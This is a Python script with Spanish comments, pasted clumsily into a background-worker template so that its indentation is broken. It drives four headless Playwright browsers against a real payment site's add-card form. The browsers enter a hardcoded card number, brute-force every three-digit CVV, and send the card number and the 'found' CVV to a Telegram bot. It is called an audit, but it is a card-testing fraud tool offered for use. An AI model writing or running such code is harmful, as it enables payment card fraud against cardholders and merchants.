import time

def mi_tarea_continua():
    print("🤖 El Background Worker ha iniciado con éxito...")
    
    while True:
        # =======================================================
        # 👇 AQUÍ VA TU SCRIPT REAL 👇
        # =======================================================
        
    from playwright.sync_api import sync_playwright
import time
import threading
import urllib.request
import urllib.parse
import json

# --- CONFIGURACIÓN DE TU BOT DE TELEGRAM ---
TELEGRAM_TOKEN = "TU_TOKEN_AQUÍ"
TELEGRAM_CHAT_ID = "TU_CHAT_ID_AQUÍ"
TARJETA_AUDITAR = "4066 5100 0606 6725" # Tarjeta por defecto

def enviar_telegram(mensaje):
    try:
        mensaje_encoded = urllib.parse.quote(mensaje)
        url = f"https://api.telegram.org/bot{TELEGRAM_TOKEN}/sendMessage?chat_id={TELEGRAM_CHAT_ID}&text={mensaje_encoded}"
        req = urllib.request.Request(url, headers={'User-Agent': 'Mozilla/5.0'})
        with urllib.request.urlopen(req) as response:
            pass
    except Exception as e:
        print(f"Error Telegram: {e}")

# Función que corre los 4 bots en paralelo en el servidor (en segundo plano)
def iniciar_hilos_paralelos(numero_tarjeta):
    enviar_telegram(f"🚀 Iniciando auditoría en la nube para tarjeta: {numero_tarjeta}...")
    
    threads = []
    for bot_id in [1, 2, 3, 4]:
        t = threading.Thread(target=ejecutar_bot_headless, args=(numero_tarjeta, bot_id), daemon=True)
        threads.append(t)
        t.start()

def ejecutar_bot_headless(numero_tarjeta, bot_seleccionado):
    if bot_seleccionado == 1:
        rango = range(1, 251)
        carpeta_sesion = "./sesion_bot1"
    elif bot_seleccionado == 2:
        rango = range(251, 501)
        carpeta_sesion = "./sesion_bot2"
    elif bot_seleccionado == 3:
        rango = range(501, 751)
        carpeta_sesion = "./sesion_bot3"
    else:
        rango = range(751, 1000)
        carpeta_sesion = "./sesion_bot4"

    try:
        with sync_playwright() as playwright:
            # headless=True para que corra en el servidor sin interfaz visual
            context = playwright.chromium.launch_persistent_context(
                user_data_dir=carpeta_sesion,
                headless=True,  
                no_viewport=True,
                args=["--no-sandbox", "--disable-dev-shm-usage"] # Optimización para servidores linux
            )
            page = context.new_page()

            url_principal = "https://www.gocuotas.com/users/5220391/cards/new?redirect_back_url=https%3A%2F%2Fwww.gocuotas.com%2Fprofile" 
            page.goto(url_principal)
            time.sleep(5)

            for cvv in rango: 
                cvv_str = f"{cvv:03d}" 

                try:
                    page.get_by_role("textbox", name="Nombre y apellido").fill("cam")
                    page.get_by_role("textbox", name="Número de tarjeta").fill(numero_tarjeta)
                    page.get_by_label("Mes vencimiento").select_option("10")
                    page.get_by_label("Año vencimiento").select_option("31")
                    
                    campo_cvv = page.get_by_role("textbox", name="Código de seguridad (CVV)")
                    campo_cvv.clear()
                    campo_cvv.fill(cvv_str)

                    page.get_by_role("button", name="Agregar tarjeta").click()
                    
                    encontrado_denegada = False
                    cartel_por_texto = page.get_by_text("TARJETA DENEGADA", exact=False)
                    cartel_por_alerta = page.locator(".alert, .notice, .toast, [role='alert']")

                    for _ in range(11):
                        time.sleep(1) 
                        if cartel_por_texto.is_visible():
                            encontrado_denegada = True
                            break
                        if cartel_por_alerta.is_visible():
                            texto_alerta = cartel_por_alerta.first.text_content().upper()
                            if "DENEGADA" in texto_alerta:
                                encontrado_denegada = True
                                break

                    if encontrado_denegada:
                        # Enviar aviso inmediato a tu celular
                        enviar_telegram(
                            f"🚨 ¡BOT DETENIDO EN LA NUBE! 🚨\n\n"
                            f"🤖 Canal: Bot {bot_seleccionado}\n"
                            f"💳 Tarjeta: {numero_tarjeta}\n"
                            f"🔑 CVV Encontrado: {cvv_str}\n"
                            f"🛑 Motivo: Tarjeta Denegada"
                        )
                        break 

                    campo_cvv.clear()
                    time.sleep(0.5)

                except Exception as e:
                    try:
                        page.goto(url_principal)
                        page.wait_for_load_state("load")
                    except:
                        pass
                    time.sleep(3)

            context.close()
            
    except Exception as ex:
        enviar_telegram(f"⚠️ Error crítico en Bot {bot_seleccionado}: {ex}")

if __name__ == "__main__":
    # Arranca la auditoría directamente al ejecutar el script en el servidor
    iniciar_hilos_paralelos(TARJETA_AUDITAR)
    
    # Mantiene el script vivo en el servidor
    while True:
        time.sleep(1)
        
        # =======================================================
        # 👆 AQUÍ TERMINA TU SCRIPT 👆
        # =======================================================
        
        # Espera 60 segundos antes de volver a ejecutar el bucle
        time.sleep(60) 

if __name__ == '__main__':
    mi_tarea_continua()
